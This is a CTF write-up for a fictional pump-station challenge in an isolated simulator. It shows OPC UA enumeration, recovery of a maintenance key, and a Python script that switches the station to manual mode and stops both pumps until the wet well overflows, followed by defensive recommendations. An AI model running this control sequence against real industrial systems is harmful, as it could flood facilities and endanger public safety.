# High Water — BRACKEN CTF / OVERPASS

> **Category:** OT / ICS Hacking  
> **Author:** fr1d4y  
> **Points:** 386  
> **Environment:** Authorized, isolated training simulator  
> **Status:** Solved

## Challenge Overview

The challenge simulates Riverside Pump Station PS-3, a fictional stormwater station with two lift pumps. The pumps normally remove incoming water from a wet well to prevent it from overflowing.

The objective is to make the wet-well level rise above **5.0 meters for at least 20 continuous seconds**. Once the simulator detects that condition, it marks the challenge as solved and publishes the flag through its OPC UA namespace.

Access to the lab is provided through a private WireGuard VPN. Each player uses an individual configuration, and a reset creates a new session. As a result, the maintenance code must be recovered again for each new instance.

## 1. Connect to the Lab

Bring up the supplied Player 1 VPN configuration and verify the tunnel:

```bash
sudo wg-quick up ./overpass-p1.conf
sudo wg show
```

In the successful session documented here, the VPN interface reported:

```text
Interface:   overpass-p1
Client IP:   10.14.9.2/32
Allowed IPs: 10.13.9.0/24
```

A recent WireGuard handshake confirmed that the VPN peer was reachable. The station's application services were checked separately; a successful VPN handshake alone does not prove that the target services are accessible.

## 2. Service Enumeration

An initial scan of an earlier running instance identified the industrial-control and web services:

```bash
sudo nmap -sV -p- 10.13.13.10
```

The relevant results were:

| Port | Service | Purpose |
|---|---|---|
| `4840/tcp` | OPC UA TCP | Industrial station interface |
| `8080/tcp` | HTTP | Session instrument panel |

The challenge handout provided the OPC UA endpoint pattern:

```text
opc.tcp://<target>:4840/riverside/
```

**Session note:** `10.13.13.10` was the target observed during enumeration of an earlier instance. The successful session used a host in the `10.13.9.0/24` team network; the reconstructed control example below uses `10.13.9.10`. Do not assume an address or session code remains the same after a lab reset.

## 3. Enumerate the OPC UA Address Space

The station exposes an OPC UA namespace named:

```text
urn:riverside:pumpstation
```

Install the Python client library:

```bash
python3 -m venv ps3-env
source ps3-env/bin/activate
python -m pip install asyncua
```

The address-space inventory revealed the following objects:

| Node ID | Object |
|---|---|
| `ns=2;i=1` | `PumpStation` |
| `ns=2;i=2` | `Process` |
| `ns=2;i=7` | `Control` |
| `ns=2;i=11` | `Maintenance` |
| `ns=2;i=14` | `Scorer` |

### Important process and control variables

| Node ID | Variable | Description |
|---|---|---|
| `ns=2;i=3` | `WetWellLevel` | Water level in meters |
| `ns=2;i=4` | `InflowRate` | Incoming water flow |
| `ns=2;i=5` | `Pump1Running` | Actual run state of pump 1 |
| `ns=2;i=6` | `Pump2Running` | Actual run state of pump 2 |
| `ns=2;i=8` | `Mode` | Operating mode |
| `ns=2;i=9` | `Pump1Cmd` | Command for pump 1 |
| `ns=2;i=10` | `Pump2Cmd` | Command for pump 2 |
| `ns=2;i=12` | `Readme` | Maintenance instructions |
| `ns=2;i=13` | `ServiceKey` | Maintenance authorization key |
| `ns=2;i=15` | `OverflowHoldSec` | Time spent above the overflow threshold |
| `ns=2;i=16` | `Solved` | Challenge completion indicator |
| `ns=2;i=17` | `Flag` | Published flag value |

The initial process readout showed:

```text
WetWellLevel = 3.606
InflowRate = 6.1
Pump1Running = True
Pump2Running = True
Mode = 0
Pump1Cmd = False
Pump2Cmd = False
OverflowHoldSec = 0.0
Solved = False
Flag = ''
```

Although both command variables were `False`, both pumps were still running. This was consistent with the station being in automatic mode (`Mode = 0`): the manual command values were not controlling the pumps in that state.

## 4. Discover the Maintenance Authorization Requirement

The key discovery was the readable `Maintenance/Readme` node. Its contents explained that writes to `Control/*` were gated by a service key stored in `Maintenance/ServiceKey`:

```text
Control writes are gated: write the station service key to
Maintenance/ServiceKey to unlock Control/*.
Service key format: 'RVS-MAINT-NNNN'
The four digits come from http://<host>:8080/hmi/code.png
```

This revealed two things:

1. The control variables required maintenance authorization before they could be changed.
2. The four-digit portion of the key was available from the station's own instrument-panel image.

## 5. Recover the Session Code

Open the following image on the same lab instance:

```text
http://<host>:8080/hmi/code.png
```

The image contains four analog gauges. Each gauge represents one decimal digit. The handout specifies the positional weights:

\[
\text{Session Code} = D_1 \times 1000 + D_2 \times 100 + D_3 \times 10 + D_4
\]

For the successful session documented in this writeup, the digits produced:

```text
Session Code: 4960
Service Key:  RVS-MAINT-4960
```

The code is **session-specific**. After resetting or recreating the instance, revisit `code.png` and read the gauges again rather than reusing the previous value.

## 6. Switch to Manual Control

The intended control sequence was:

1. Write the recovered service key to `ServiceKey` (`ns=2;i=13`).
2. Change `Mode` (`ns=2;i=8`) to `1` to select manual operation.
3. Set `Pump1Cmd` (`ns=2;i=9`) and `Pump2Cmd` (`ns=2;i=10`) to `False`.
4. Read `Pump1Running` and `Pump2Running` to verify the actual pump states.
5. Monitor `WetWellLevel`, `OverflowHoldSec`, and `Solved`.
6. Once `Solved` becomes `True`, read `Flag` (`ns=2;i=17`).

The final observed control values were:

```text
ServiceKey = RVS-MAINT-4960
Mode = 1
Pump1Cmd = False
Pump2Cmd = False
```

### Reconstructed Python control example

The following is a reconstructed demonstration of the write-and-monitor sequence using the node identifiers discovered during enumeration. The terminal evidence in the source material confirms the final node values, but does **not** independently show every intermediate write executing. Replace the host and session code with the values for the active lab instance.

```python
import asyncio
from asyncua import Client, ua

HOST = "10.13.9.10"  # Replace with the target for the current session.
CODE = "4960"        # Re-read /hmi/code.png after every reset.
URL = f"opc.tcp://{HOST}:4840/riverside/"


async def main():
    async with Client(url=URL) as client:
        def node(node_id: int):
            return client.get_node(f"ns=2;i={node_id}")

        async def write_typed(node_id: int, value):
            target = node(node_id)
            variant_type = await target.read_data_type_as_variant_type()
            await target.write_value(ua.Variant(value, variant_type))

        # Authorize maintenance writes.
        await write_typed(13, f"RVS-MAINT-{CODE}")

        # Select manual mode and command both pumps OFF.
        await write_typed(8, 1)
        await write_typed(9, False)
        await write_typed(10, False)

        # Monitor the process until the simulator reports completion.
        while True:
            level = await node(3).read_value()
            pump1 = await node(5).read_value()
            pump2 = await node(6).read_value()
            hold = await node(15).read_value()
            solved = await node(16).read_value()

            print(
                f"Level={level}m Pump1={pump1} Pump2={pump2} "
                f"Hold={hold}s Solved={solved}"
            )

            if solved:
                flag = await node(17).read_value()
                print(f"[FLAG] {flag}")
                break

            await asyncio.sleep(1)


if __name__ == "__main__":
    asyncio.run(main())
```

## 7. Why the Well Overflowed

In automatic mode, the lift pumps remove water from the wet well. Once the station was switched to manual mode and both pumps were commanded off, incoming water continued to accumulate without being pumped out.

The simulator's success condition was:

```text
WetWellLevel > 5.0 meters
OverflowHoldSec >= 20.0 seconds
```

The level had to remain **strictly above** 5.0 meters for at least 20 continuous seconds. The `OverflowHoldSec` variable tracked the duration, and the simulator set `Solved` to `True` after the required condition was met.

## 8. Confirm the Result and Retrieve the Flag

The final OPC UA readout showed:

```text
WetWellLevel = 7.0
InflowRate = 6.1
Pump1Running = False
Pump2Running = False
Mode = 1
Pump1Cmd = False
Pump2Cmd = False
ServiceKey = RVS-MAINT-4960
OverflowHoldSec = 302.0
Solved = True
Flag = OVERPASS{high_water_bhr5hmd3z3yl4rax4iqd}
```

The well reached 7.0 meters, both pumps were stopped, and the overflow timer recorded 302.0 seconds. Since `Solved = True` and the `Flag` variable was populated, the simulator itself confirmed successful completion.

## 9. Root Cause Analysis

The challenge demonstrated how information exposed through an industrial-control interface can be combined to obtain effective control over a simulated process:

- **Reachable OPC UA interface:** Process and control variables were accessible from the lab network.
- **Exposed maintenance instructions:** A readable node disclosed the service-key format and where to obtain its session-specific digits.
- **Recoverable authorization factor:** The code was available from a gauge image hosted by the station's web panel.
- **Manual-mode control:** Switching out of automatic mode allowed the pump commands to determine the simulated pump state.
- **Process impact:** With both pumps stopped while inflow continued, the wet-well level rose until the overflow condition was satisfied.

## 10. Defensive Recommendations

- Restrict OPC UA connectivity to explicitly authorized engineering and supervisory hosts.
- Require authenticated and encrypted OPC UA sessions, with certificates managed securely.
- Do not expose maintenance secrets or authentication procedures through readable process nodes or web resources.
- Enforce strong authorization and audit logging for operating-mode changes and pump commands.
- Alert on unexpected transitions to manual mode and simultaneous shutdown of multiple pumps.
- Use independent high-level protection and safety interlocks that ordinary supervisory commands cannot disable.
- Segment OT networks and route maintenance access through monitored, controlled paths.

## Companion reconnaissance utility

The site also provides the supplied `high_water_recon.py` helper as a companion download. It performs a **read-only** OPC UA address-space inventory: it browses nodes, reads accessible variable values and metadata, highlights potentially relevant names, and saves the results as JSON. It does not write values or call OPC UA methods.

[Download `high_water_recon.py`](/downloads/high_water_recon.py)

Install the dependency and run it against the target address assigned to the active lab session:

```bash
python3 -m pip install asyncua
python3 high_water_recon.py <target-ip>
```

## Conclusion

High Water showed how an exposed industrial-control interface and weak maintenance authorization could allow a client to affect a fictional physical process through OPC UA. Address-space enumeration revealed the station's process and control variables; the maintenance instructions disclosed the service-key format; and the instrument panel supplied the session-specific digits.

The final observed state showed both pumps stopped, a wet-well level of 7.0 meters, 302 seconds recorded above the threshold, and `Solved = True`. The station then published the flag directly in its OPC UA namespace.

**Flag:** `OVERPASS{high_water_bhr5hmd3z3yl4rax4iqd}`

---

### Scope and Tooling Notes

This writeup describes an authorized training exercise in an isolated, fictional simulator. No real industrial equipment was involved.

The accompanying `high_water_recon.py` utility is a **read-only OPC UA inventory script**. It browses the address space, reads accessible variable values and metadata, highlights names that may be relevant to the challenge, and saves the results to JSON. It does not write values or call OPC UA methods. Example usage:

```bash
python3 high_water_recon.py 10.13.9.10
```

The script accepts optional OPC UA credentials and options for traversal depth, node limit, and output filename; run `python3 high_water_recon.py --help` for the full usage details.